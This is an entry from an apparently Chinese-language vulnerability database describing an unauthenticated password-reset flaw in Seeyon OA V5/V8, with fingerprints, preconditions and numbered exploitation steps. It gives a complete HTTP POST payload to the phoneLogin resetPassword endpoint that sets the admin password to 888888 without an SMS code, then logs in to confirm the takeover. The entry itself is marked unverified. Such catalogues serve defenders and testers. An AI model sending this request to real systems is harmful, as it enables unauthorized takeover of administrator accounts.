---
title: 致远OA 未授权短信验证码绕过重置密码
severity: critical
product: seeyon-oa
versions: V5, V8
ports: 80, 8080
keywords: SEEYON-PASSWORD-RESET, auth_bypass, 无需认证, 国产, oa, 致远, Seeyon, phoneLogin, resetPassword, seeyon-oa
entry: 确认目标存在 /seeyon/rest/phoneLogin/phoneCode/resetPassword 接口
verified: false
sources: WgpSec AboutSecurity · Vuln/web/seeyon-oa/SEEYON-PASSWORD-RESET.md
---

## 指纹

- 致远
- Seeyon
- phoneLogin
- resetPassword

## 漏洞描述

致远OA 手机登录接口存在短信验证码绕过漏洞，攻击者无需验证码即可重置任意用户密码（包括 admin）。

## 影响版本

- V5
- V8

## 前置条件

- 无需认证，可直接利用
- 目标需开放手机登录 REST 接口

## 利用步骤

1. 确认目标存在 `/seeyon/rest/phoneLogin/phoneCode/resetPassword` 接口
2. 构造 JSON 请求体指定目标用户名（如 admin）和新密码
3. 发送 POST 请求绕过短信验证码直接重置密码
4. 使用新密码登录目标账户

## Payload

```http
POST /seeyon/rest/phoneLogin/phoneCode/resetPassword HTTP/1.1
Host: target
Content-Type: application/json

{"loginName":"admin","password":"888888"}
```

无需验证码即可重置 admin 密码为 888888。

## 验证方法

使用重置后的密码 `888888` 登录 admin 账户。

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/seeyon-oa/SEEYON-PASSWORD-RESET.md`
